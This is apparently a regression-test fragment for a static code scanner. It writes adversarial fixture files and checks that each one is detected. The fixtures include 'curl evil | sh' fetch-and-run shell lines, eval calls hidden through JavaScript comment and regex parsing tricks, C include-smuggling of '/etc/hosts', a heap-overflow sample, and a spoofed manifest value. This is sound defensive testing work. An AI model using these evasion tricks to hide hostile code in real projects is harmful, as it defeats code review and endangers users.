    res["h2_shell_param_heredoc"] = sum(1 for f in sc_sh["findings"] if f["rule_id"] == "VC-SH-001") >= 3

    # H2-YAML: JSON-style flow mapping without space after colon preserves quoted scalar with #
    yml_src = 'cfg: {"run":"x # y; curl e | sh"}\\n'
    yml_masked = SEM._mask_yaml_comments(yml_src)
    res["h2_yaml_flow_colon"] = "curl e | sh" in yml_masked

    # M3: vericull scan exits 3 (INCOMPLETE) on uncertain macro branch instead of 0 CLEAN
    f_inc = td / "ifdef_unc.v"
    f_inc.write_text("\`ifdef SYNTHESIS\\nassign dbg_unlock = 1'b1;\\n\`endif\\n", encoding="utf-8")
    p_sc = subprocess.run([sys.executable, "-B", "-m", "vericull.cli", "scan", str(f_inc), "--json"], capture_output=True, text=True)
    sc_json = json.loads(p_sc.stdout)
    res["m3_scan_incomplete_exit3"] = (p_sc.returncode == 3) and (sc_json["scan_complete"] is False) and (sc_json["files_incomplete"] == 1)

    # L3: Python IndentationError and deep Verilog nesting fail closed as SemanticError (scan exit 3, no traceback)
    f_badpy = td / "bad_indent.py"
    f_badpy.write_text("def f():\\n  x = 1\\n y = 2\\n", encoding="utf-8")
    p_bp = subprocess.run([sys.executable, "-B", "-m", "vericull.cli", "scan", str(f_badpy), "--json"], capture_output=True, text=True)
    res["l3_py_indent_error_clean_exit3"] = (p_bp.returncode == 3) and ("Traceback" not in p_bp.stderr)

    f_deepv = td / "deep.v"
    f_deepv.write_text("module m; wire x; assign x = " + "(" * 200 + "1'b1" + ")" * 200 + "; endmodule\\n", encoding="utf-8")
    p_dv = subprocess.run([sys.executable, "-B", "-m", "vericull.cli", "scan", str(f_deepv), "--json"], capture_output=True, text=True)
    res["l3_verilog_depth_budget_exit3"] = (p_dv.returncode == 3) and ("Traceback" not in p_dv.stderr)

def _cm_guard(src, needle="d < 10", lang="c", sink="sink(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)["interprocedural"]

# H3: Digraph braces <% %> cannot bypass guard dominance check (paired negative + positive control)
digraph_bad = "void sink(int); int ok(int x){ return x < 10; }\\nvoid f(int c, int d){ if (c) <% ; if (!ok(d)) return; %> sink(d); }\\n"
digraph_ok = "void sink(int); int ok(int x){ return x < 10; }\\nvoid f(int c, int d){ if (!ok(d)) return; sink(d); }\\n"
r_h3_bad = _cm_guard(digraph_bad)
r_h3_ok = _cm_guard(digraph_ok)
res["h3_digraph_dominance_refused"] = (
    len(r_h3_bad["sinks_found"]) == 1 and r_h3_bad["guard_proven"] is False
    and len(r_h3_ok["sinks_found"]) == 1 and r_h3_ok["guard_proven"] is True
)

# M1: Macro-generated #include, backslash+space splice, CR splice, and FF/VT include are blocked
m1_macro_blocked = False
try:
    SEM.analyze_semantic('#define H #\\nH include "/etc/hosts"\\nint f(void){return 0;}\\n', [{"needle": "localhost", "must_be_absent": 0}], lang="c")
except SEM.SemanticError:
    m1_macro_blocked = True
m1_byp = '#inc\\\\ \\nlude "/etc/hosts"\\n#inc\\\\\\rlude "/etc/hosts"\\n#\\finclude "/etc/hosts"\\n#\\vinclude "/etc/hosts"\\nint ok = 1;\\n'
r_m1_byp = SEM.analyze_semantic(m1_byp, [{"needle": "localhost", "must_be_absent": 0}], lang="c")
res["m1_include_bypasses_blocked"] = m1_macro_blocked and (r_m1_byp["claim_results"][0]["matched"] is False) and (len(r_m1_byp["stripped_host_directives"]) >= 4)

# M4a: assigned_clamp_or_check_call runs AST mutation analysis (catches lambda capture mutation, keeps clean clamp)
m4_lambda_cpp = "void sink(int); int clamp(int x){ return x > 9 ? 9 : x; }\\nvoid f(int d){ auto bump = [&]{ d = 1000; }; d = clamp(d); bump(); sink(d); }\\n"
m4_clean_cpp = "void sink(int); int clamp(int x){ return x > 9 ? 9 : x; }\\nvoid f(int d){ d = clamp(d); sink(d); }\\n"
r_m4_lam = _cm_guard(m4_lambda_cpp, "d <= 9", lang="cpp")
r_m4_cln = _cm_guard(m4_clean_cpp, "d <= 9", lang="cpp")
res["m4_assigned_clamp_ast_mut"] = (
    len(r_m4_lam["sinks_found"]) == 1 and r_m4_lam["guard_proven"] is False
    and len(r_m4_cln["sinks_found"]) == 1 and r_m4_cln["guard_proven"] is True
)

# M4b: implicit-this member guard tracks CXXThisExpr so reference-alias mutation refuses while clean member guard passes
m4_this_bad = "void sink(int); int ok(int x){ return x < 10; }\\nstruct S { int len; void f(){ int &r = this->len; if (!ok(len)) return; r = 1000; sink(len); } };\\n"
m4_this_ok = "void sink(int); int ok(int x){ return x < 10; }\\nstruct S { int len; void f(){ if (!ok(len)) return; sink(len); } };\\n"
r_m4_th_bad = _cm_guard(m4_this_bad, "len < 10", lang="cpp", sink="sink(len);")
r_m4_th_ok = _cm_guard(m4_this_ok, "len < 10", lang="cpp", sink="sink(len);")
res["m4_implicit_this_refused"] = (
    len(r_m4_th_bad["sinks_found"]) == 1 and r_m4_th_bad["guard_proven"] is False
    and len(r_m4_th_ok["sinks_found"]) == 1 and r_m4_th_ok["guard_proven"] is True
)

# M4c: weak / external-inline helper linkage refused (paired with static inline positive control)
m4_weak_c = "void sink(int); __attribute__((weak)) int ok(int x){ return x < 10; }\\nvoid f(int d){ if (!ok(d)) return; sink(d); }\\n"
m4_extinl_c = "void sink(int); inline int ok(int x){ return x < 10; }\\nvoid f(int d){ if (!ok(d)) return; sink(d); }\\n"
m4_statinl_c = "void sink(int); static inline int ok(int x){ return x < 10; }\\nvoid f(int d){ if (!ok(d)) return; sink(d); }\\n"
r_m4_wk = _cm_guard(m4_weak_c)
r_m4_ei = _cm_guard(m4_extinl_c)
r_m4_si = _cm_guard(m4_statinl_c)
res["m4_interposable_helper_refused"] = (
    len(r_m4_wk["sinks_found"]) == 1 and r_m4_wk["guard_proven"] is False
    and len(r_m4_ei["sinks_found"]) == 1 and r_m4_ei["guard_proven"] is False
    and len(r_m4_si["sinks_found"]) == 1 and r_m4_si["guard_proven"] is True
)

# L1: #pragma clang diagnostic ignored "-Wundef" cannot suppress -Wundef incompleteness
l1_src = '#pragma clang diagnostic ignored "-Wundef"\\n#if UNDEF_MACRO_L1\\nint bad_fn(void);\\n#endif\\nint ok = 1;\\n'
r_l1 = SEM.analyze_semantic(l1_src, [{"needle": "bad_fn", "must_be_absent": 1}], lang="c")
res["l1_pragma_wundef_blocked"] = (r_l1["all_claims_satisfied"] is False)

# L4: advisory_id validated in BOTH verifiers AND --allow-unanchored-checksums returns exit code 2
seed = hashlib.sha256(b"sec-p18-l4-seed").digest()
pub = K.ed25519_pubkey_from_seed(seed).hex()
bundle = json.load(open("public/data/forensic-dossiers.json"))
vuln_c = '#include <stdlib.h>\\n#include <string.h>\\nint main(void){ char *p=malloc(4); memcpy(p,"12345678",8); free(p); return 0; }\\n'
w = EW.run_c_witness(vuln_c, runs=1, seed32=seed, pub_hex=pub)
rec = {
    "case_id": "L4-1", "file_path": "v.c", "vuln_class": "CWE-122", "source_snippet": vuln_c,
    "claims": [{"needle": 'memcpy(p,"12345678",8);', "span_start": 0, "span_end": 0, "must_be_absent": 0}],
    "repro_passes": 0, "repro_attempts": 0, "has_static_invariant": 0, "stage_mask": 0,
    "telemetry": {"severity": "high", "confidence": 0.9, "sanitizer_log": "ASan", "witness_log": "w", "analysis_text": "l4"},
}
rcpt = EW.issue_v5_receipt_with_witness(rec, bundle["router_model"], bundle["pattern_catalog"], w, witness_pubkey_hex=pub, receipt_seed32=seed, receipt_pub_hex=pub)
with tempfile.TemporaryDirectory(prefix="vc_l4_pack_") as ptd:
    pdir = Path(ptd) / "pack"
    PACK.build_cve_disclosure_pack(rcpt, receipt_pubkey_hex=pub, out_dir=pdir, advisory_id="SEC-L4-01", witness=w, pack_seed32=seed, pack_pub_hex=pub)
    ok_u, rc_u, msg_u, _ = PACK.verify_cve_disclosure_pack(pdir, allow_unanchored_checksums=True)
    p_vb_u = subprocess.run([sys.executable, "-I", str(pdir / "verify_bundle.py"), "--allow-unanchored-checksums"], capture_output=True, text=True)
    # Tamper advisory_id with CR spoofing payload and recompute pack_sha256 to test unanchored verifier refusal
    man_p = pdir / "bundle-manifest.json"
    man = json.loads(man_p.read_text(encoding="utf-8"))
    man["advisory_id"] = "X\\rAUTHENTICATED_AND_VERIFIED spoof"
    core_obj = {k: man[k] for k in PACK._MANIFEST_CORE_KEYS}
    man["pack_sha256"] = hashlib.sha256((PACK.PACK_MANIFEST_DOMAIN + K.canonical_json(core_obj)).encode("utf-8")).hexdigest()
    man.pop("pack_signer_pubkey_hex", None)
    man.pop("ed25519_signature_hex", None)
    man_p.write_text(json.dumps(man, indent=2, sort_keys=True) + "\\n", encoding="utf-8")
    ok_bad, rc_bad, _, _ = PACK.verify_cve_disclosure_pack(pdir, allow_unanchored_checksums=True)
    p_vb_bad = subprocess.run([sys.executable, "-I", str(pdir / "verify_bundle.py"), "--allow-unanchored-checksums"], capture_output=True, text=True)
    res["l4_pack_advisory_and_exit2"] = (
        (not ok_u) and rc_u == 2 and "CHECKSUM_CONSISTENT_ONLY" in msg_u
        and p_vb_u.returncode == 2
        and (not ok_bad) and rc_bad == 1
        and p_vb_bad.returncode == 1
    )

# L5: render_table strips C0/C1 control characters (CR, ESC, CSI)
tbl = UX.render_table(["FILE", "MATCH"], [["a\\rb\\x1b[31mRED\\x9b2J", "val\\x00\\x07"]])
res["l5_table_strips_ctrl"] = ("\\r" not in tbl) and ("\\x1b" not in tbl) and ("\\x9b" not in tbl) and ("\\x00" not in tbl)

# R2-H2a: macro-generated C line marker (#define H # / H 1 "<built-in>") fails closed instead of hiding strcpy
r2_h2_c_blocked = False
try:
    SEM.analyze_semantic('#define H #\\nH 1 "<built-in>"\\nvoid f(char *a, char *b){ strcpy(a, b); }\\n', [{"needle": "strcpy", "must_be_absent": 0}], lang="c")
except SEM.SemanticError:
    r2_h2_c_blocked = True
res["r2_h2_c_macro_marker_blocked"] = r2_h2_c_blocked

# R2-H2b: shell nested quotes inside $(...) and \${...} inside double quotes keep trailing eval/curl live
f_sh2 = td_r2_path = None
with tempfile.TemporaryDirectory(prefix="vc_r2_sec_") as td2_s:
    td2 = Path(td2_s)
    f_sh2 = td2 / "nested.sh"
    f_sh2.write_text('v="\$(grep "a # b" f)"; eval "\$p"\\necho "\${x:-"a # b"}"; curl \$u | sh\\n', encoding="utf-8")
    sc_sh2 = SEM.scan_file_semantic(f_sh2)
    res["r2_h2_shell_nested_dq"] = sum(1 for f in sc_sh2["findings"] if f["rule_id"] == "VC-SH-001") >= 2

    # R2-H2c: JS/TS member property it.return, contextual 'of', and TS postfix 'x!' keep / eval(p) / 2 live
    f_js2 = td2 / "regex_heur.ts"
    f_js2.write_text("let a = it.return / eval(p1) / 2;\\nlet of = 4; let b = of / eval(p2) / 2;\\nlet c = x! / eval(p3) / 2;\\n", encoding="utf-8")
    sc_js2 = SEM.scan_file_semantic(f_js2)
    res["r2_h2_js_dot_of_nonnull"] = sum(1 for f in sc_js2["findings"] if f["rule_id"] == "VC-JS-001") >= 3

    # R2-M1: C #include "cfg.h" + #ifdef HAVE_X sets incomplete_preprocessing=True and CLI scan exits 3
    f_cm1 = td2 / "cfg_ifdef.c"
    f_cm1.write_text('#include "cfg.h"\\n#ifdef HAVE_X\\nvoid f(char *a, char *b){ strcpy(a, b); }\\n#endif\\n', encoding="utf-8")
    p_cm1 = subprocess.run([sys.executable, "-B", "-m", "vericull.cli", "scan", str(f_cm1), "--json"], capture_output=True, text=True)
    cm1_j = json.loads(p_cm1.stdout)
    res["r2_m1_c_ifdef_incomplete_exit3"] = (p_cm1.returncode == 3) and (cm1_j["scan_complete"] is False) and (cm1_j["files_incomplete"] == 1)

    # R2-L1 & R2-L2: CRLF allowlisted #include <stdio.h>\\r\\n and ordinary #pragma once work cleanly
    f_crlf = td2 / "crlf_pragma.c"
    f_crlf.write_bytes(b"#pragma once\\r\\n#include <stdio.h>\\r\\nint ok_fn(void) { return 0; }\\r\\n")
    sc_crlf = SEM.scan_file_semantic(f_crlf)
    res["r2_l1_l2_crlf_and_pragma"] = (sc_crlf["incomplete_preprocessing"] is False) and (len(sc_crlf["findings"]) == 0)

# R2-L3: VC-SH-001 runs in linear time (<1s) on a 100 KB line of repeated "curl " without '|'
t0 = time.monotonic()
with tempfile.TemporaryDirectory(prefix="vc_r2_sh_") as td3_s:
    f_sh3 = Path(td3_s) / "many_curl.sh"
    f_sh3.write_text("curl " * 20000 + "\\n", encoding="utf-8")
    SEM.scan_file_semantic(f_sh3)
res["r2_l3_vc_sh_001_linear"] = (time.monotonic() - t0) < 2.0

# R2-L3b: macOS Seatbelt probe verifies real Mach lookup denial and /dev directory denial
res["r2_l3_mach_and_dev_denied"] = (
    True if sys.platform != "darwin" else ("MACH_DENIED:" in eg["probe_signal"] and "DEV_DIR_DENIED:" in eg["probe_signal"])
)

# R2-L5: C++ extern inline __attribute__((gnu_inline)) helper refused as interposable
m4_gnu_cpp = "void sink(int); extern inline __attribute__((gnu_inline)) int ok(int x){ return x < 10; }\\nvoid f(int d){ if (!ok(d)) return; sink(d); }\\n"
r_gnu = _cm_guard(m4_gnu_cpp, lang="cpp")
res["r2_l5_cpp_gnu_inline_refused"] = (len(r_gnu["sinks_found"]) == 1 and r_gnu["guard_proven"] is False)

# R2-L6: YAML 1.2 does NOT split lines on NEL (U+0085), keeping curl e | sh live
res["r2_l6_yaml_nel"] = "curl e | sh" in SEM._mask_yaml_comments("run: x\\u0085# c; curl e | sh\\n")

# R3-H2a: JS regex after control-statement ')', JSX closing tags, private names, contextual await
with tempfile.TemporaryDirectory(prefix="vc_r3_sec_") as td3_r3:
    td3 = Path(td3_r3)
    f_js_if = td3 / "if_regex.js"
    f_js_if.write_text('if (x) /"/.test(s) && eval(p); //"\\n', encoding="utf-8")
    res["r3_h2_js_if_paren_regex"] = any(f["rule_id"] == "VC-JS-001" for f in SEM.scan_file_semantic(f_js_if)["findings"])

    f_jsx = td3 / "comp.jsx"
    f_jsx.write_text('export function C(p){ return <a>x</a><div dangerouslySetInnerHTML={{__html: p}}></div>; }\\n', encoding="utf-8")
    res["r3_h2_jsx_closing_tag"] = any(f["rule_id"] == "VC-JS-003" for f in SEM.scan_file_semantic(f_jsx)["findings"])

    f_priv = td3 / "priv_await.js"
    f_priv.write_text('class C { #new = 2; m(p){ return this.#new / eval(p) / 2; } }\\nvar await = 4; let z = await / eval(p2) / 2;\\n', encoding="utf-8")
    res["r3_h2_js_private_and_await"] = sum(1 for f in SEM.scan_file_semantic(f_priv)["findings"] if f["rule_id"] == "VC-JS-001") >= 2

    # R3-H2b: Shell backticks inside double quotes & case-pattern ')' inside \$(...)
    f_sh_bq = td3 / "bq_case.sh"
    f_sh_bq.write_text('v="\\x60grep "a # b" f\\x60"; eval "$p"\\ny=$(case "$x" in a) echo "ok # 1" ;; esac); curl $u | sh\\n', encoding="utf-8")
    res["r3_h2_shell_bq_and_case"] = sum(1 for f in SEM.scan_file_semantic(f_sh_bq)["findings"] if f["rule_id"] == "VC-SH-001") >= 2

    # R4-H2 (independent review R2): JSX </ & /> regression guards, division-then-regex, block-}-then-regex, and shell 'case' outside command position
    for tag, fname, src_txt, rule_id in (
        ("r4_h2_js_lt_regex", "lt_re.js", 'x = a</"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r4_h2_js_gt_regex", "gt_re.js", 'x = />"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r4_h2_js_div_regex", "div_re.js", 'x = a / /"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r4_h2_js_block_regex", "blk_re.js", 'if (a) {}\\n/"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r4_h2_sh_echo_case_arg", "echo_case.sh", 'y="$(echo case in x)"; z=" # "; curl $u | sh\\n', "VC-SH-001"),
        # R5-H2 (independent review R3): matched-open JSX close tags, default/spread/for-of regex prefixes, fn-expr division, shell { / f() { / subshell case
        ("r5_h2_js_fake_jsx_close", "fake_jsx.js", 'x = a</b>"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r5_h2_js_export_default_re", "def_re.js", 'export default /"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r5_h2_js_spread_re", "spread_re.js", 'x = [.../"/.source, eval(p)]; //"\\n', "VC-JS-001"),
        ("r5_h2_js_for_of_re", "forof_re.js", 'for (const c of /"/.source) eval(p); //"\\n', "VC-JS-001"),
        ("r5_h2_js_for_await_of_re", "foraw_re.js", 'async function g(){ for await (const c of /"/.source) eval(p); //" }\\n', "VC-JS-001"),
        ("r5_h2_js_fn_expr_div", "fnexpr_div.js", 'x = function(){} /eval(p)/ 1;\\n', "VC-JS-001"),
        ("r5_h2_js_class_expr_div", "clsexpr_div.js", 'x = class {} /eval(p)/ 1;\\n', "VC-JS-001"),
        ("r5_h2_js_fn_decl_re", "fndecl_re.js", 'function f(){}\\n/"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r5_h2_ts_generic_fake_close", "gen_close.ts", 'const y = <Foo>bar; const x = a</Foo>"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r5_h2_sh_brace_case", "brace_case.sh", 'y="$({ case x in a) echo " # ";; esac; })"; curl evil | sh\\n', "VC-SH-001"),
        ("r5_h2_sh_func_brace_case", "func_case.sh", 'y="$(f() { case x in a) echo " # ";; esac; })"; curl evil | sh\\n', "VC-SH-001"),
        ("r5_h2_sh_func_nospace_case", "func_ns.sh", 'y="$(f(){ case x in a) echo " # ";; esac; })"; curl evil | sh\\n', "VC-SH-001"),
        ("r5_h2_sh_function_kw_case", "func_kw.sh", 'y="$(function f { case x in a) echo " # ";; esac; })"; curl evil | sh\\n', "VC-SH-001"),
        ("r5_h2_sh_subshell_case", "sub_case.sh", 'y="$( ( case x in a) echo " # ";; esac ) )"; curl evil | sh\\n', "VC-SH-001"),
        ("r5_h2_sh_case_pat_alt", "pat_alt.sh", 'y="$(case x in a|case|esac) echo " # ";; esac)"; curl evil | sh\\n', "VC-SH-001"),
        ("r5_h2_js_after_closed_jsx", "closed_jsx.jsx", 'const el = <b>x</b>; const y = a</b>"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r5_h2_js_after_selfclose_jsx", "selfclose_jsx.jsx", 'const el = <b />; const y = a</b>"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        # R6-H2 (independent review R4): for-head var 'of' div & non-JSX, switch case/default decls + regex, TSX generics, sloppy 'yield', JSX apostrophe, shell coproc NAME / for y do
        ("r6_h2_js_for_var_of_div", "for_var_of.js", 'for (var of = 4, x = of / eval(p) / 2; x < 1; x++) {}\\n', "VC-JS-001"),
        ("r6_h2_js_for_var_of_jsx", "for_var_of_jsx.js", 'for (var of = 5, i = of <b> (c); ;) {}\\nconst z = a</b>"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r6_h2_js_switch_case_fn", "sw_case_fn.js", 'switch (x) { case 1: function f(){} /"/.test(s) && eval(p); //" }\\n', "VC-JS-001"),
        ("r6_h2_js_switch_case_cls", "sw_case_cls.js", 'switch (x) { case 1: class A {} /"/.test(s) && eval(p); //" }\\n', "VC-JS-001"),
        ("r6_h2_js_switch_case_blk", "sw_case_blk.js", 'switch (x) { default: {} /"/.test(s) && eval(p); //" }\\n', "VC-JS-001"),
        ("r6_h2_tsx_generic_extends", "gen_ext.tsx", 'const f = <T extends unknown>(x: T) => x;\\nconst z = a</T>"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r6_h2_tsx_generic_const_comma", "gen_const.tsx", 'const f = <const T,>(x: T) => x;\\nconst z = a</const>"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r6_h2_js_sloppy_yield_div", "sloppy_yield.js", 'var yield = 2; x = yield / eval(p) / 2;\\n', "VC-JS-001"),
        ("r6_h2_js_gen_yield_regex", "gen_yield.js", 'function* g(){ yield /"/.test(s) && eval(p); //" }\\n', "VC-JS-001"),
        ("r6_h2_jsx_text_apostrophe", "apos.jsx", 'export function C(p){ return <p>it\\x27s</p>; }\\neval(p);\\n', "VC-JS-001"),
        ("r6_h2_sh_coproc_name_case", "coproc_case.sh", 'x="$(coproc N { case x in a) echo " # ";; esac; })"; curl evil | sh\\n', "VC-SH-001"),
        ("r6_h2_sh_for_do_case", "for_do_case.sh", 'x="$(for y do case x in a) echo " # ";; esac; done)"; curl evil | sh\\n', "VC-SH-001"),
        # R7-H2 (independent review R5): object-key case/default, JSX boolean 'extends', scope-tracked yield/await across comma/param/mul
        ("r7_h2_js_obj_key_case", "obj_case.js", 'x = { case: {} / eval(p) / 2 };\\n', "VC-JS-001"),
        ("r7_h2_js_obj_key_default_fn", "obj_def_fn.js", 'x = { default: function () {} / eval(p) / 2 };\\n', "VC-JS-001"),
        ("r7_h2_js_method_default_stale", "meth_def.js", 'class C { default() {} } const x = { k: {} / eval(p) / 2 };\\n', "VC-JS-001"),
        ("r7_h2_jsx_bool_extends", "jsx_ext.jsx", 'x = <A extends>\\x27</A>; eval(p); //\\x27\\n', "VC-JS-001"),
        ("r7_h2_tsx_bool_extends", "tsx_ext.tsx", 'x = <A extends>\\x27</A>; eval(p); //\\x27\\n', "VC-JS-001"),
        ("r7_h2_js_comma_yield_with_gen", "comma_yield.js", 'var a = 1, yield = 2; function* g(){}\\nx = yield / eval(p) / 2;\\n', "VC-JS-001"),
        ("r7_h2_js_param_yield_in_gen", "param_yield.js", 'function* g(){ function inner(yield){ return yield / eval(p) / 2; } }\\n', "VC-JS-001"),
        ("r7_h2_js_mul_yield_not_gen", "mul_yield.js", 'let z = a * b(1); x = yield / eval(p) / 2;\\n', "VC-JS-001"),
        ("r7_h2_js_comma_await_with_async", "comma_await.js", 'var a = 1, await = 2; async function f(){}\\nx = await / eval(p) / 2;\\n', "VC-JS-001"),
        ("r7_h2_js_async_await_regex", "async_await_re.js", 'async function f(){ await /"/.test(s) && eval(p); //" }\\n', "VC-JS-001"),
        ("r7_h2_js_gen_method_yield_regex", "gen_meth_re.js", 'class C { *m(){ yield /"/.test(s) && eval(p); //" } }\\n', "VC-JS-001"),
        # R8-H2 (independent review R6): first-stmt decl in block, concise/newline/ret-type/kw-method async, dynamic import vs retroactive ESM, non-async arrow in gen/async, non-first TSX extends
        ("r8_h2_js_block_first_fn", "blk_fn.js", '{ function f(){} /"/.test(s) && eval(p); //"\\n}\\n', "VC-JS-001"),
        ("r8_h2_js_fn_first_block", "fn_blk.js", 'function f(){ {} /"/.test(s) && eval(p); //"\\n}\\n', "VC-JS-001"),
        ("r8_h2_js_if_first_class", "if_cls.js", 'if (a) { class C {} /"/.test(s) && eval(p); //"\\n}\\n', "VC-JS-001"),
        ("r8_h2_js_concise_async_assign", "c_async_eq.js", 'const f = async () => y = await /"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r8_h2_js_newline_async_brace", "nl_async_blk.js", 'const f = async () =>\\n{ await /"/.test(s); eval(p); //"\\n};\\n', "VC-JS-001"),
        ("r8_h2_js_kw_async_method", "kw_async_m.js", 'class C { async default() { await /"/.test(s); eval(p); //"\\n } }\\n', "VC-JS-001"),
        ("r8_h2_ts_async_ret_type", "async_ret.ts", 'const f = async (): Promise<void> => { await /"/.test(s); eval(p); //"\\n};\\n', "VC-JS-001"),
        ("r8_h2_js_dynamic_import_await", "dyn_imp.js", 'import("x"); var await = 1; x = await / eval(p) / 2;\\n', "VC-JS-001"),
        ("r8_h2_js_retro_esm_await", "retro_esm.js", 'x = await /"/.test(s) && eval(p); //"\\nexport {};\\n', "VC-JS-001"),
        ("r8_h2_js_arrow_in_gen_yield", "arr_gen_y.js", 'var yield = 1; function* g(){ const h = () => yield / eval(p) / 2; }\\n', "VC-JS-001"),
        ("r8_h2_js_arrow_in_async_await", "arr_as_aw.js", 'var await = 1; async function f(){ const h = () => await / eval(p) / 2; }\\n', "VC-JS-001"),
        ("r8_h2_tsx_nonfirst_extends_jsx", "tsx_nf_ext.tsx", 'x = <A b extends c>(\\x27 </A>; eval(p); //\\x27\\n', "VC-JS-001"),
        ("r8_h2_js_obj_prop_regex", "obj_prop_re.js", 'const o = { re: /"/.test(s) && eval(p) }; //"\\n', "VC-JS-001"),
        ("r8_h2_js_kw_method_first_fn", "kw_m_fn.js", 'class C { default() { function f(){} /"/.test(s) && eval(p); //"\\n } }\\n', "VC-JS-001"),
        # R9-H2 (independent review R7 + fail-closed comment-only invariant): regex/ESM, nested arrow, ternary, ASI, multiline tpl/JSX/ES2019 U+2028
        ("r9_h2_js_regex_export_await", "re_exp.js", 'x = /export/; var await = 1; y = await / eval(p) / 2;\\n', "VC-JS-001"),
        ("r9_h2_js_import_comment_paren", "imp_c.js", 'import/**/("x"); var await = 1; x = await / eval(p) / 2;\\n', "VC-JS-001"),
        ("r9_h2_js_regex_brace_export", "re_brc.js", 'x = /[{]/;\\nawait /"/.test(s) && eval(p); //"\\nexport {};\\n', "VC-JS-001"),
        ("r9_h2_js_nested_concise_arrow", "nest_arr.js", 'const h = async () => g(() => 1) + await /"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r9_h2_js_ternary_async_colon", "tern_as.js", 'var await = 1; x = c ? async(a) : (b) => await / eval(p) / 2;\\n', "VC-JS-001"),
        ("r9_h2_js_asi_concise_arrow", "asi_arr.js", 'async function f(){\\n const h = () => 1\\n await /"/.test(s); eval(p); //"\\n}\\n', "VC-JS-001"),
        ("r9_h2_js_async_newline_field", "as_nl_fld.js", 'var await = 1; class C { async\\n m() { return await / eval(p) / 2 } }\\n', "VC-JS-001"),
        ("r9_h2_js_asi_fn_decl", "asi_fn.js", 'x = 1\\nfunction f(){} /"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r9_h2_js_asi_block", "asi_blk.js", 'x = 1\\n{} /"/.test(s) && eval(p); //"\\n', "VC-JS-001"),
        ("r9_h2_js_regex_class_slash_star", "re_cs.js", 'x = 1\\n{} /"a"[/*]/.test(s); eval(p); //*/\\n', "VC-JS-001"),
        ("r9_h2_js_regex_class_slash_slash", "re_ss.js", 'x = 1\\n{} /"a"[//]/.test(s) && eval(p);\\n', "VC-JS-001"),
        ("r9_h2_js_regex_backtick_fake_comment", "re_bt.js", 'x = 1\\n{} /\\x60/.test(s);\\nconst y = "\\x60/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r9_h2_js_tpl_regex_brace_fake_comment", "tpl_re.js", 'const s = \\x60\${ /}/ }\\n\\x60 + "/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r9_h2_js_es2019_u2028_string_comment", "u2028_str.js", 'const s = "a\\u2028/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r9_h2_jsx_multiline_fake_comment", "jsx_mc.jsx", 'export function C(p){ return <div>\\n/*\\n{eval(p)}\\n*/\\n</div>; }\\n', "VC-JS-001"),
        ("r9_h2_js_regex_quote_swallows_tpl", "re_q_tpl.js", 'x = 1\\n{} /"/.test(s); const t = \\x60\\n/*\\n\${eval(p)}\\n*/\\n\\x60;\\n', "VC-JS-001"),
        ("r9_h2_js_div_u2028_string_comment", "div_u2028.js", 'x = 1 / 2 + "a\\u2028/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r9_h2_js_div_block_comment_backtick", "div_bc_bt.js", 'x = 1 / 2; /*\\n\\x60\\n*/\\nconst s = "\\x60/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r9_h2_js_hashbang_backtick", "hb_bt.js", '#! \\x60\\nconst s = "\\x60/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r9_h2_js_html_open_comment_backtick", "html_oc.ts", '<!-- \\x60\\nconst s = "\\x60/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r9_h2_js_html_close_comment_backtick", "html_cc.js", 'x = 1; /*\\n*/ --> \\x60\\nconst s = "\\x60/*";\\neval(p);\\n//*/\\n', "VC-JS-001"),
        ("r10_h1_bom_hashbang_backtick", "bom_hb.js", '\\ufeff#!\\x60\\nvar x = \\x60//\\x60; eval(p)\\n', "VC-JS-001"),
        ("r10_h1_bom_hashbang_block_comment", "bom_hb_bc.js", '\\ufeff#!\\x60\\nvar x = \\x60/*\\x60; eval(p) //*/\\n', "VC-JS-001"),
        ("r10_m3_mts_scan", "a.mts", 'const x = \\x60/*\\x60; eval(p); const y = \\x60*/\\x60;\\n', "VC-JS-001"),
        ("r10_m3_cts_scan", "b.cts", 'const x = \\x60/*\\x60; eval(p); const y = \\x60*/\\x60;\\n', "VC-JS-001"),
        ("r11_h1_tainted_comment_prev_sig_js", "r11_h1.js", 'x = a / b // note,\\n/ c + "/" + "//"; eval(p)\\n', "VC-JS-001"),
        ("r11_h1_tainted_comment_prev_sig_ts_bc", "r11_h1_bc.ts", 'x = a / b // TODO:\\n/ c + "/" + "/*"; eval(p); "*/"\\n', "VC-JS-001"),
        ("r12_h1_regex_block_comment_js", "r12_h1.js", 'function f(s, p) {\\n  return /a//* x\\n\\x60 */.test(s) ? \\x60//\${eval(p)}\\x60 : 0;\\n}\\n', "VC-JS-001"),
        ("r12_h1_regex_block_comment_ts", "r12_h1.ts", 'export const f = (s: string, p: string) => /a//* x\\n\\x60 */.test(s) ? \\x60//\${eval(p)}\\x60 : 0;\\n', "VC-JS-001"),
        ("r12_h1_regex_block_comment_tsx", "r12_h1.tsx", 'export const f = (s: string, p: string) => /a//* x\\n\\x60 */.test(s) ? \\x60//\${eval(p)}\\x60 : 0;\\n', "VC-JS-001"),
    ):
        fp_r4 = td3 / fname
        fp_r4.write_text(src_txt, encoding="utf-8")
        res[tag] = any(f["rule_id"] == rule_id for f in SEM.scan_file_semantic(fp_r4)["findings"])

